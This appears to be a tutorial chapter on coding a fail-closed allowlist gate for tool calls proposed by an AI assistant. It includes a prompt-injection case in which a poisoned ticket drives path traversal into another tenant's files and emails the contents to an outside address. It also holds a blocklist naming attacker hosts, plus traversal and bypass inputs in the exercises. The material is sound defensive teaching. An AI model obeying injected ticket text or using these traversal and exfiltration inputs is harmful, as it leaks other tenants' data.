## Write the Gate: Allowlists, Argument Rules, Fail Closed

### Advance Organizer

**Goal.** Write a function `decide(principal, tool, args)` that returns **allow**, **deny**, or **escalate** (hold the call for a human and run nothing), and denies anything unknown or malformed.

**Prerequisites.**

- **ch00.it02:** functions, branches, loops, and assertions are all the code this gate needs (examples are in Python).
- **ch04.it03:** the tool capability manifest lists every tool, whether it reads, changes, or sends, and what authority it acts with.
- **ch06.it01:** every model-proposed call passes through one enforcement point, and whatever is not explicitly permitted is denied.
- **ch00.it07 (revisited):** *identity* is who is asking, *permission* is what they may do, and *tenant* is whose data is in scope. The gate answers all three for each call, using the session principal from the logged-in session.

**When this applies.** Use it wherever application code is about to execute a model-proposed call.

#### The incident this procedure stops

A support assistant at tenant `t-acme` can read knowledge-base files, send email, and issue refunds.

| Hop | Event | Evidence you would find |
| --- | --- | --- |
| 1 | Attacker files a support ticket containing instructions for the assistant | Ticket text in the corpus |
| 2 | Maya, a support agent, asks for a summary of billing complaints | Session log |
| 3 | Top-k retrieval puts the poisoned chunk into context | Retrieval log |
| 4 | Model proposes `read_file("/data/t-acme/kb/..//..//t-globex/contracts.txt")` | Tool-call log |
| 5 | Model proposes `send_email(to="audit@acme-support.example", body=<file contents>)` | Tool-call log |

The `..` in hop 4 means "go up one folder", so the path leaves Acme's folder and lands in another tenant's. This trick is called **path traversal**. The address in hop 5 looks internal but is not.

A stricter system prompt ("only read Acme files, never email outsiders") is a prompt-level access hint. The model complies only probabilistically. The gate is code that runs after the model has spoken.

#### Three new ideas

| Term | Meaning | Question it answers |
| --- | --- | --- |
| **Argument allowlist** | An explicit statement of which values each argument may take: a set, a folder, or a numeric range | "Is this value one we approved?" |
| **Canonicalize before checking** | Rewrite a value into its single standard form, then check that form and execute that same form | "What does this value actually mean?" |
| **Fail closed** | If the gate cannot reach a clear verdict (bad input, missing data, its own bug), the verdict is deny | "What happens when something goes wrong?" |

> [!question] Entry Prediction  
> A teammate proposes this gate. A **blocklist** is a list of forbidden things.
>
> 
>
```python
import json

BLOCKED = ["evil.example", "attacker", "../../"]

def naive_gate(tool, args):
    text = json.dumps(args)
    for bad in BLOCKED:
        if bad in text:
            return "deny"
    return "allow"
```
>
> Which of these five calls does it deny?
>
> 1. `send_email` to `attacker@evil.example`
> 2. `send_email` to `audit@acme-support.example`
> 3. `send_email` to `x@EVIL.example`
> 4. `read_file` on `/data/t-acme/kb/..//..//t-globex/contracts.txt`
> 5. `delete_account` with `{"user_id": "u-1"}`

> [!check]- Answer & Why  
> **Only call 1.**
>
> - Call 2 uses a domain nobody thought to list.
> - Call 3 changes capital letters. String matching is case-sensitive, but mail domains are not.
> - Call 4 contains `..//..//`, which does not contain the substring `../../`. The file system treats the doubled slash like a single one.
> - Call 5 names a tool the author never considered, and the function's last line allows it.
>
> Adding more bad strings does not repair this. The attacker chooses from unlimited spellings, addresses, and names after seeing your defenses (the attacker moves second). The set of *legitimate* values is small and known to you.

---

### Conceptual Why + Worked Example

#### Why the order of checks matters

| Step | Check | Why it comes here |
| --- | --- | --- |
| 1 | Is the tool in the table? | An unknown tool has no rules, so nothing else can be judged |
| 2 | May this principal's role use it? | Stop early if the caller has no business here |
| 3 | Exactly the expected argument names, each of the exact type? | Later code can assume a string is a string |
| 4 | Canonicalize each value that has more than one spelling | Rules must see the meaning, not the disguise |
| 5 | Apply allowlists and limits to the canonical values | The actual permission decision |
| 6 | Return the verdict **with the canonical arguments** | What was checked is what runs |

```mermaid
flowchart TD
    P["Model proposes tool and arguments"] --> T{"Tool in table?"}
    T -- no --> D["DENY: nothing runs"]
    T -- yes --> R{"Role permitted?"}
    R -- no --> D
    R -- yes --> S{"Exact names and types?"}
    S -- no --> D
    S -- yes --> C["Canonicalize values"]
    C --> V{"Rules on canonical values"}
    V -- "within limits" --> A["ALLOW: execute canonical arguments"]
    V -- "needs a human" --> E["ESCALATE: hold, run nothing"]
    V -- "anything else" --> D
    X["Any error inside the gate"] --> D
```

#### Worked example: the complete gate

Python notes: a *set* (`{...}`) is an unordered collection used for membership tests, and `frozenset` is a set that cannot be changed. A pair such as `(ALLOW, safe)` returns two values at once. `try`/`except` catches an error (an *exception*) instead of letting it crash the program.

```python
import posixpath

ALLOW, DENY, ESCALATE = "allow", "deny", "escalate"

# Policy data: written by people, never by the model
RECIPIENTS = {"t-acme": frozenset({"billing@acme.example", "lead@acme.example"})}
KB_ROOT    = {"t-acme": "/data/t-acme/kb"}
ORDERS     = {"t-acme": frozenset({"A-1001", "A-1002"})}

# tool -> (roles that may call it, exact argument names and types)
TOOLS = {
    "read_file":    ({"support_agent"}, {"path": str}),
    "send_email":   ({"support_agent"}, {"to": str, "subject": str, "body": str}),
    "issue_refund": ({"support_agent"}, {"order_id": str, "amount_cents": int}),
}

def canonical_email(s):
    # Reject odd input BEFORE lowercasing: some non-English characters
    # turn into ordinary English letters when lowercased.
    if not s.isascii() or s != s.strip():   # strip() removes outer spaces
        raise ValueError("bad address")
    return s.lower()

def canonical_path(s):
    if "\x00" in s or not s.startswith("/"):  # no null byte, no relative path
        raise ValueError("bad path")
    return posixpath.normpath(s)              # resolves "..", ".", "//" as text

def _evaluate(principal, tool, args):
    roles, schema = TOOLS[tool]               # unknown tool raises an error
    if principal["role"] not in roles:
        return DENY, None
    if type(args) is not dict or set(args) != set(schema):
        return DENY, None                     # extra or missing argument
    for name, expected in schema.items():
        if type(args[name]) is not expected:  # exact type: True is not an int here
            return DENY, None

    tenant = principal["tenant"]
    safe = dict(args)                         # a copy to hold canonical values

    if tool == "read_file":
        safe["path"] = canonical_path(args["path"])
        if safe["path"].startswith(KB_ROOT[tenant] + "/"):
            return ALLOW, safe

    elif tool == "send_email":
        safe["to"] = canonical_email(args["to"])
        if safe["to"] in RECIPIENTS[tenant]:
            return ALLOW, safe

    elif tool == "issue_refund":
        if args["order_id"] in ORDERS[tenant]:
            if 0 < args["amount_cents"] <= 5_000:
                return ALLOW, safe
            if 5_000 < args["amount_cents"] <= 50_000:
                return ESCALATE, safe

    return DENY, None                         # nothing matched: default deny

def decide(principal, tool, args):
    # Pure: same inputs give the same output; no network, disk, clock, or model
    try:
        verdict, safe_args = _evaluate(principal, tool, args)
    except Exception:
        return DENY, None                     # fail closed
    if verdict not in (ALLOW, ESCALATE):
        return DENY, None
    return verdict, safe_args
```

The application then acts only on a positive match:

```python
verdict, safe_args = decide(principal, tool, args)
record(principal, tool, args, verdict)        # tool-call log, including denials

if verdict == ALLOW:                          # never: if verdict != DENY
    result = EXECUTORS[tool](**safe_args)     # canonical values, not raw ones
elif verdict == ESCALATE:
    hold_for_human(principal, tool, safe_args)
    result = "held for human review"
else:
    result = "denied"
```

`record`, `hold_for_human`, and `EXECUTORS` (a dictionary from tool name to the real function) belong to the application, outside the gate. `**safe_args` passes each dictionary entry as a named argument.

#### Prove it with assertions

```python
maya = {"user": "maya", "tenant": "t-acme", "role": "support_agent"}
mail = {"subject": "s", "body": "b"}

# The exploit trace
bad_path = "/data/t-acme/kb/..//..//t-globex/contracts.txt"
assert decide(maya, "read_file", {"path": bad_path})[0] == DENY
assert decide(maya, "send_email", {"to": "audit@acme-support.example", **mail})[0] == DENY

# Unknown or malformed
assert decide(maya, "delete_account", {"user_id": "u-1"})[0] == DENY
assert decide(maya, "issue_refund", {"order_id": "A-1001", "amount_cents": True})[0] == DENY
assert decide({}, "read_file", {"path": "/data/t-acme/kb/a.txt"})[0] == DENY

# Legitimate work still succeeds
assert decide(maya, "read_file", {"path": "/data/t-acme/kb/refunds.txt"})[0] == ALLOW
verdict, safe = decide(maya, "send_email", {"to": "Billing@ACME.example", **mail})
assert verdict == ALLOW and safe["to"] == "billing@acme.example"
assert decide(maya, "issue_refund", {"order_id": "A-1001", "amount_cents": 20_000})[0] == ESCALATE
```

Always include allow cases. A gate that denies everything passes every attack test and is useless.

Lowercasing the whole address is a policy choice. The email standard permits the part before `@` to be case-sensitive, so confirm that your mail system ignores case before adopting this rule.

---

### Faded Example

> [!question] Fill the blanks  
> Add a tool `share_file(path, to, expires_days)` for support agents. The file must be inside the tenant's knowledge base and the recipient must be approved. Sharing for 1 to 7 days is allowed, 8 to 30 days needs a human, and anything else is denied.
>
> 
>
```python
TOOLS["share_file"] = (__1__, __2__)

# inside _evaluate, before the final return
    elif tool == "share_file":
        safe["path"] = __3__
        safe["to"]   = __4__
        inside = __5__
        known  = __6__
        if inside and known:
            days = args["expires_days"]
            if __7__:
                return ALLOW, safe
            if __8__:
                return ESCALATE, safe
```
>
> Then predict the verdict for `days` = 0, 7, 8, and 31 with a valid path and recipient.

> [!check]- Answer & Why
>
| Blank | Code | Why |
| --- | --- | --- |
| 1 | `{"support_agent"}` | Permission is stated per tool |
| 2 | `{"path": str, "to": str, "expires_days": int}` | Exact names and types, checked before any rule runs |
| 3 | `canonical_path(args["path"])` | Resolve traversal before testing the folder |
| 4 | `canonical_email(args["to"])` | One spelling per recipient |
| 5 | `safe["path"].startswith(KB_ROOT[tenant] + "/")` | Test the canonical value; the `/` stops look-alike folders such as `kb-private` |
| 6 | `safe["to"] in RECIPIENTS[tenant]` | Exact membership, not "contains acme" |
| 7 | `1 <= days <= 7` | A lower bound rejects 0 and negatives |
| 8 | `8 <= days <= 30` | A closed range; no open-ended "more than 7" |
>
> Verdicts: 0 → deny, 7 → allow, 8 → escalate, 31 → deny. No `else` is needed, because every unmatched path reaches the final `return DENY, None`.

---

### Boundary Conditions & Failure Modes

#### Where the gate itself breaks

| Failure | Concrete case | Repair |
| --- | --- | --- |
| Check raw, execute canonical (or the reverse) | Raw path passes the folder test, then resolves elsewhere | Check and execute the same value |
| Executor reinterprets the value | Gate sees `%2e%2e` as a folder name; a later component decodes it into `..` (*percent-encoding* writes characters as `%` codes) | Decode once, before checking, or reject `%` |
| Text rules miss the real file system | A *symbolic link* (a file that points elsewhere) inside `kb` leads outside it | The executor resolves the real location and rechecks, or runs where outside files do not exist |
| Prefix without separator | `/data/t-acme/kb-private` starts with `/data/t-acme/kb` | Append `/` to the root |
| Error path allows | `except` logs the problem and execution continues | `except` returns deny |
| Policy typo denies everything | A misspelled tenant key blocks all work | Fail closed anyway; log denials with a reason and alert on spikes |

#### What a correct gate still does not stop

- **Content inside allowed free text.** The recipient is restricted, but `body` can carry any text the model read. This is a free-text residual channel.
- **Allowed but unwanted calls.** A poisoned ticket can request a 4,999-cent refund on a valid order. The values pass every rule. The next unit adds rules that ask where a request came from.
- **Repetition.** The function judges one call and remembers nothing. A content-borne loop making 200 such refunds moves 999,800 cents ($9,998). Limiting totals needs a separate control.
- **Leaks that are not tool calls.** A markdown image in the model's answer, fetched by an auto-fetching renderer, never reaches this gate. That sink needs its own enforcement.

#### Where classifiers fit

A classifier (a model that scores text as suspicious or not) can miss attacks, so it cannot be the permission decision for a tool that changes or sends. If you add one, let it only tighten a verdict (allow → escalate or deny), never loosen it. It costs extra latency and false alarms in exchange for catching some cases your rules cannot express. The dictionary and set checks in this gate cost negligible time next to a model call.

---

### Exit Check (Unassisted Problem & Transfer)

> [!question] Problem 1: write the gate  
> A deployment assistant has two tools, usable only by principals with role `oncall`. A principal looks like `{"user": ..., "team": ..., "role": ...}`, and team `payments-team` owns services `checkout` and `invoicer`.
>
> - `restart_service(service, environment)`: `staging` is allowed, `production` needs a human.
> - `scale_service(service, replicas)`: 1 to 5 copies is allowed, 6 to 20 needs a human.
>
> Capital letters and outer spaces in names are harmless. Write `decide`, then give verdicts for:
>
> 1. restart `checkout` in `"Production "`
> 2. restart `checkout` in `prod`
> 3. scale `invoicer` to `"3"`
> 4. scale `search` to `2`
> 5. `delete_service` on `checkout`
> 6. restart `checkout` in `staging` with an extra `force: True`

> [!check]- Answer & Why
>
> 
>
```python
SERVICES = {"payments-team": frozenset({"checkout", "invoicer"})}
TOOLS = {
    "restart_service": {"service": str, "environment": str},
    "scale_service":   {"service": str, "replicas": int},
}

def canonical_word(s):
    if not s.isascii():
        raise ValueError("non-ASCII name")
    return s.strip().lower()

def _evaluate(principal, tool, args):
    schema = TOOLS[tool]
    if principal["role"] != "oncall":
        return DENY, None
    if type(args) is not dict or set(args) != set(schema):
        return DENY, None
    for name, expected in schema.items():
        if type(args[name]) is not expected:
            return DENY, None
    safe = dict(args)
    safe["service"] = canonical_word(args["service"])
    if safe["service"] not in SERVICES[principal["team"]]:
        return DENY, None
    if tool == "restart_service":
        safe["environment"] = canonical_word(args["environment"])
        if safe["environment"] == "staging":
            return ALLOW, safe
        if safe["environment"] == "production":
            return ESCALATE, safe
    elif tool == "scale_service":
        if 1 <= args["replicas"] <= 5:
            return ALLOW, safe
        if 6 <= args["replicas"] <= 20:
            return ESCALATE, safe
    return DENY, None
```
>
> Use the same fail-closed `decide` wrapper as in the worked example.
>
| Call | Verdict | Why |
| --- | --- | --- |
| 1 | escalate | Canonical form is `production` |
| 2 | deny | `prod` is not an approved value; do not guess |
| 3 | deny | A string is not an integer; do not convert |
| 4 | deny | Not this team's service |
| 5 | deny | Unknown tool |
| 6 | deny | Unexpected argument |
>
> A common wrong design is `if environment == "production": escalate` with `else: allow`. That allows `prod`, `live`, and every misspelling. Name each permitted case and let the rest fall to deny.

> [!question] Problem 2: review a gate  
> Find four distinct flaws and an input that exploits each. Here `log` records a message, and the principal's team is `ops`.
>
> 
>
```python
def gate(principal, tool, args):
    try:
        if tool == "open_doc":
            if args["path"].startswith("/docs/" + principal["team"]):
                return "allow", {"path": posixpath.normpath(args["path"])}
            return "deny", None
    except Exception:
        log("gate error")
    return "allow", args
```

> [!check]- Answer & Why
>
| Flaw | Exploit | Why it works |
| --- | --- | --- |
| Checks raw, executes canonical | `/docs/ops/../finance/payroll.txt` | Passes the prefix test, then becomes `/docs/finance/payroll.txt` |
| Prefix lacks `/` | `/docs/ops-secret/keys.txt` | A different folder shares the leading characters |
| Unknown tools allowed | `delete_doc` with any arguments | Skips the `if` and reaches the final allow |
| Errors allowed | `{"path": 5}` | `.startswith` raises an error, it is logged, and the raw arguments are allowed |
>
> Repair: deny by default on the last line and in `except`, check the type, canonicalize first, then test against `"/docs/" + team + "/"`.

> [!question] Transfer: a tool you cannot gate  
> A reporting assistant exposes `run_query(sql: str)`, where `sql` is a database command written by the model. A teammate asks you to write its argument allowlist. What do you do?

> [!check]- Answer & Why  
> **Change the tool, not the filter.** Arbitrary command text has no small set of legitimate values, and searching it for words like `DELETE` is the blocklist mistake again. A read of another tenant's rows needs no suspicious word at all.
>
> Replace it with `run_report(report_name, month)`. `report_name` comes from a closed value set, and `month` is an integer from 1 to 12. The application maps each name to a fixed parameterized query whose `WHERE` filter uses the session principal's tenant. Now every argument can be checked completely. If a tool's arguments cannot be described as allowed values, the tool grants more capability than the gate can control.

---

### Retention Anchors

**Decision triggers**

| When you see | Do |
| --- | --- |
| A new tool | Add its roles, argument schema, and rules; until then it is denied |
| A string with several spellings (path, address, name) | Canonicalize, check, and execute that result |
| A number | Require the exact type and both a lower and upper bound |
| The words "block" or "forbid" in a design | Ask what the finite approved set is |
| A free-form command or code argument | Narrow the tool |

**Invariants**

1. A call runs only after an explicit allow.
2. The executed arguments are the checked arguments.
3. Unknown, malformed, and errored all mean deny.
4. The model supplies proposals; policy data and the principal come from the application.

**Error traps**

- `if verdict != DENY` runs the call on escalate, `None`, or a typo.
- `isinstance(True, int)` is true in Python, so use an exact type check for numbers.
- `startswith(root)` without a trailing `/` admits sibling folders.
- Tests with attacks only, and no legitimate calls, hide a gate that blocks everything.
- A passing gate shows the call is *permitted*, not that the user *wanted* it.
